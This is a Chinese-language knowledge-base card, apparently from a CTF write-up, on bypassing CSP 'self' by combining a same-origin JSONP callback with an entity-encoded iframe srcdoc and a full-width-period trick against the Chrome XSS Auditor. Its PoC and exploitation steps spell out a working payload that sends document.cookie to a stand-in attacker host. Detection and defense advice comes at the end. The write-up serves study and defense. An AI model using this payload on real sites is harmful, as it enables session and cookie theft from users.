---
id: web-generic-xss-csp-self-jsonp-srcdoc-html-entity-quote-backslash-escape
title: CSP default-src 'self' 下同源 JSONP 回调执行任意 JS：反射点转义引号/反斜杠时改用 iframe srcdoc 无引号属性 + 全数值 HTML 实体编码，并用 。→\u3002 失配绕过 Chrome XSS Auditor
type: scenario
domain: web
path: web/generic/xss
technique: csp-self-jsonp-srcdoc-html-entity-escape-and-unicode-mismatch-auditor-bypass
tags:
- xss
- csp
- csp-bypass
- jsonp
- callback
- srcdoc
- iframe
- html-entity
- xss-auditor
- chrome
- reflection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T13:30:43+08:00'
  notes: 已对照原文与 5 张图核对：/api/v2 JSON 错误回显、/api/v1 text/html 反射、CSP default-src 'self'; object-src 'none'、JSONP ?callback=test 返回 test({...})、直接 <script src> 被转义为 https:\/\/...<\/script>、<iframe srcdoc= 无引号属性 + 全数值 HTML 实体、Firefox 弹窗（图 02）、句号被 JSON 转义成 \u3002（图 03 响应 {"error":"route \u3002 does not exist."}）制造 XSS Auditor 失配、callback 用 parent.location.href 带出 cookie 均与原文一致。已修正卡片：按原文「正反斜杠、单双引号会被转义」补全转义字符集为 / \ ' "（原文示例亦含 \/），并补回触发条件中缺失的 \u3002。dedup recommendation=new（top related 为既有 CSP self JSONP 与 auditor 失配卡）；无 sources 字段、domain=web 与 path 首段一致、无比赛名。原文无组件版本，已 --clear。未验证点：未在 Chrome 74 实机复测。
url: /docs/web/generic/xss/web-generic-xss-csp-self-jsonp-srcdoc-html-entity-quote-backslash-escape/
draft: false
kb_aliases:
- CSP self JSONP callback
- iframe srcdoc 数值实体绕过转义
- 引号反斜杠被转义时注入 script
- srcdoc 无引号属性实体编码
- 。 转义 u3002 XSS Auditor
- Chrome XSS Auditor 绕过
- JSONP callback 反射 XSS
---

## 一句话结论

API 版本路由 `/api/v1/<payload>` 把路径原样回显进错误消息且 `Content-Type: text/html`（反射 XSS 点），CSP 是 `default-src 'self'; object-src 'none'`（内联被禁、同源外链可执行）。响应会转义 `"` `'` `/` `\`，直接写的 `</script>` 变成 `<\/script>` 无法闭合；于是改用 `<iframe srcdoc=` **无引号属性**，把 srcdoc 的值整个写成 HTML 数值实体（`&#34;` `&#47;` `&#61;` … 全部是实体，不含任何引号/反斜杠），解码后 srcdoc 文档里就是 `<script src="https://同源/api/v1/posts?callback=...">` —— 同源 JSONP 回调端点（`?callback=` 原样拼入 JS）被 CSP `'self'` 放行、任意 JS 执行。Chrome 74 的 XSS Auditor 会拦截 URL 与响应一致的反射：在 srcdoc 值里塞若干中文句号 `。`，后端 JSON 化时把它转成 `\u3002`，URL 与响应文本失配，Auditor 放行；回调里用 `parent.location.href='http://xss/?'%2bdocument.cookie` 带出 bot cookie 得 flag。

## 原理

- **反射点**：`/api/v2/post` 返回 `{"status":false,"message":"'\/post' not found.","data":[]}`（`\/post` 中路径被回显进 JSON 字符串）。`/api/v2/<img>` 因响应 `Content-Type: application/json` 不按 HTML 解析；试到 `/api/v1/posts` 后再试 `/api/v1/<img>`，响应 `Content-Type: text/html; charset=UTF-8` 且路径原样回显 → 反射型 XSS。
- **CSP**：响应头 `Content-Security-Policy: default-src 'self'; object-src 'none'`。script-src 回落 default-src → 只允许同源脚本，内联 `<script>`/事件处理器被拦，`object-src 'none'` 禁插件。
- **同源 JSONP 端点**：hint「API supports JSONP」；`/api/v1/posts?callback=test` 返回 `test({...})` —— callback 参数被原样拼进 JS 响应，且该响应可作为 `<script src>` 加载执行。callback 可控（`test` 传入 `alert(1);console.log` 之类表达式）→ 同源脚本执行任意 JS → CSP `'self'` 形同虚设。
- **转义问题**：直接注入 `<script src=https://rblog.../api/v1/posts?callback=alert(1);console.log></script>` 的响应会把 `\` 和引号转义成 `<script src=https:\/\/...\/api\/v1\/posts?callback=alert(1);console.log><\/script>` —— `<\/script>` 不能闭合 script 标签。fuzz 标点发现只转义正反斜杠 `/` `\` 与单双引号 `'` `"`（尖括号不转义）。
- **srcdoc + 数值实体绕过**：`<iframe srcdoc=` 属性不用引号，属性值里凡需要引号/斜杠/等号的字符全写 HTML 数值实体：`&#60;` `<`、`&#115;` `s`、`&#32;` 空格、`&#61;` `=`、`&#34;` `"`、`&#47;` `/`、`&#63;` `?`、`&#40;` `(` …… 实体的文本里没有 `"`、`'`、`\`，后端无从转义；浏览器 HTML 解析器在解析属性值时解码实体，srcdoc 文档内容变成 `<script src="https://同源/api/v1/posts?callback=...">...</script>`。`about:srcdoc` 文档继承父页 origin，所以该外链仍属同源，CSP `default-src 'self'` 放行 → 加载 JSONP 响应执行。
- **XSS Auditor 与其绕过**：Chrome 74（2019 年最新）默认开启 XSS Auditor：若响应中出现与请求 URL 原文一致的危险脚本片段则拒绝执行（Firefox 无此机制，所以 Firefox 已能弹窗）。rblog 的响应 JSON 化会把非 ASCII 字符（`。`）转成 `\u3002`（截图响应 `{"error":"route \u3002...`）。在 srcdoc 的未加引号属性值里（纯文本位置，不影响解析）放若干 `。`，URL 里的 `。` 与响应里的 `。` 不一致 → Auditor 的比对失配 → 不再拦截。
- **带外**：callback 写成 `parent.location.href='http://xsshost/?'%2bdocument.cookie;console.log`，在 iframe srcdoc 里 `parent` 指向父页（同源），把 rblog 域下的 cookie（含 flag）带到攻击者服务器（截图中请求 `xss.f1sh.site/?...cookie=...`）。
- **为何必须 iframe srcdoc 而非直接 `<script src>`**：直接写 `<script src=...>` 的响应会因转义出现 `<\/script>` 无法闭合；srcdoc 属性值靠实体解码重建标签，且 srcdoc 内的 `<script>` 是正常文档解析（innerHTML 不执行 script 的限制不适用这里——本题反射点直接是 HTML 文档正文）。

## 触发条件

- 反射型 XSS 点把路径/参数回显进 `Content-Type: text/html` 的响应；本例为带版本号路由的 JSON 错误消息（`/api/v1/<x>`）。
- CSP 为 `default-src 'self'`（script-src 只有同源、无 nonce/strict-dynamic），内联被禁但同源外链可用。
- 同源存在 JSONP/callback 端点（`?callback=` 原样拼入 JS 且未做标识符白名单），响应可被 `<script src>` 执行。
- 反射点会转义引号/正反斜杠导致不能直接写 `<script src=...>`（只转义 `/`、`\`、`'`、`"`，不转义 `<>`）。
- 目标使用带 XSS Auditor 的旧 Chrome（约 Chrome 4~78；本题 Chrome 74）；且后端会对 URL 中的非 ASCII 字符做 Unicode/JSON 转义（`。`→`\u3002`）以制造失配。
- iframe 未被 sandbox 去掉 `allow-same-origin`（srcdoc 文档需继承父源）。

## 利用步骤

1. 看完前端 JS（`rblog.js`）拿到 `/api/v2/posts`；请求 `/api/v2/post` 见 JSON 错误回显 `'\/post' not found.`；`/api/v2/<x>` 因 Content-Type: application/json 不解析。
2. 猜/试版本路由 `/api/v1/posts`、`/api/v1/<img>`：响应 `text/html` 且路径回显 → 反射点。
3. 看响应头 CSP：`default-src 'self'; object-src 'none'` → 需要同源脚本源。
4. `?callback=test` 返回 `test({...})` → 同源 JSONP 端点，可注入 `alert(1);console.log` 等表达式。
5. 直接 `<script src=https://.../api/v1/posts?callback=alert(1);console.log></script>`：响应转义引号/斜杠为 `https:\/\/...><\/script>`，标签不能闭合 → 放弃。
6. 换 `<iframe srcdoc=`（无引号）+ 全数值实体编码整段 `<script src="..."></script>`；在 srcdoc 值里塞若干 `。`；整体 URL 编码（`%3Ciframe%20srcdoc=...`）成 payload。
7. callback 换为带外：`parent.location.href='http://xsshost/?'%2bdocument.cookie;console.log`（+ 实体编码进 srcdoc），Report URL 给 bot。
8. bot（Chrome 74）访问 → XSS 执行 → cookie 带出 → 得 flag。

## PoC

```text
# 1) 版本路由反射点
GET /api/v2/<img>                 -> Content-Type: application/json（不解析）
GET /api/v1/<img>                 -> Content-Type: text/html; charset=UTF-8（反射）

# 2) CSP & JSONP
Content-Security-Policy: default-src 'self'; object-src 'none'
GET /api/v1/posts?callback=test   -> test({...})

# 3) 直接 <script src> 被转义（失败）
?callback=<script src=https://HOST/api/v1/posts?callback=alert(1);console.log></script>
#  响应: <script src=https:\/\/HOST\/api\/v1\/posts?callback=alert(1);console.log><\/script>

# 4) srcdoc + 数值实体（无引号/反斜杠），解码后为
<iframe srcdoc=&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#32;&#115;&#114;&#99;&#61;&#34;https&#58;&#47;&#47;HOST&#47;api&#47;v1&#47;posts&#63;callback&#61;parent.location.href&#61;&#39;http&#58;&#47;&#47;xsshost&#47;?&#39;%2bdocument.cookie&#59;console.log&#34;&#62;&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;>
#   实体解码后的 srcdoc 内容：
#   <script src="https://HOST/api/v1/posts?callback=parent.location.href='http://xsshost/?'%2bdocument.cookie;console.log"></script>

# 5) Chrome 74 XSS Auditor 失配：在 srcdoc 值中塞若干中文句号
/api/v1/%3Ciframe%20srcdoc=。。。。。&#60;...同上实体...&#62;
#  响应中 。 被 JSON 转义为 \u3002 -> URL(。) 与响应(\u3002) 失配 -> Auditor 放行
```

原 payload 实测：Firefox 直接弹窗；Chrome 74 用第 5 步的中文句号失配后成功，Report 给 bot 后打回请求携带 `document.cookie` 的 flag。

## 变体与关联

- **同主题既有卡**：[[web-generic-xss-csp-self-jsonp-callback-bypass]]（CSP script-src 'self' + 同源 JSONP callback 的通用卡，未涉及反射转义与 srcdoc 实体）；[[web-generic-xss-csp-self-error-page-script-src-srcdoc]]（CSP self 下同源错误页回显路径作外链 JS + iframe srcdoc，解决 innerHTML 不执行 script）；[[web-generic-xss-jsonp-callback-html-content-type-reflected-xss]]（JSONP 回调 + text/html 反射）；[[web-generic-xss-srcdoc-html-entity-keyword-filter-bypass]]（srcdoc + HTML 实体绕关键字过滤）。
- **本卡独有**：反射点转义引号/反斜杠时的「srcdoc 无引号属性 + 全数值实体」组合；以及用「非 ASCII 被后端 JSON 转义（。→\u3002）」实现 XSS Auditor 失配锚点（同类失配原理见 [[web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass]]；CDN http→https 失配见 [[web-generic-xss-chrome-xss-auditor-cdn-http-https-upgrade-mismatch]]）。
- **编码变体**：也可用 `&#x3c;` 十六进制实体；若反射点未转义引号则直接 `<script src>` 即可不必 srcdoc。
- **边界**：Chrome 78 起移除 XSS Auditor；CSP 若含 nonce/strict-dynamic，同源 JSONP 外链可能被拒；sandbox 去掉 allow-same-origin 时 srcdoc 变为不透明源、无法加载同源脚本。

## 检测与防御

- **防御**：错误页/路由 404 不回显原始请求路径，或在 JSON/HTML 上下文分别正确转义；CSP 用 nonce/hash + `strict-dynamic` 或把 `script-src` 收窄到具体脚本路径（不要泛放 `'self'`）；JSONP 端点下线或对 callback 做严格标识符白名单（`^[A-Za-z0-9_.]+$`）并返回 `application/javascript` + `X-Content-Type-Options: nosniff`；Could 白名单 CSP 需注意同源任意可执行 JS 的端点。
- **检测**：访问日志中出现 `srcdoc`、`%26%23`/`&#` 大量数值实体、`callback=` 带非标识符字符；`/api/v1/posts?callback=` 被当作脚本加载（Referer 为同站页面）；CSP 违规报告中出现同源脚本被加载但页面没有合法引用。
- **注意**：XSS Auditor 已废弃（Chrome 78 移除），`X-XSS-Protection` 已废弃，不得作为防护；旧浏览器上的「失配绕过」只是历史技巧。
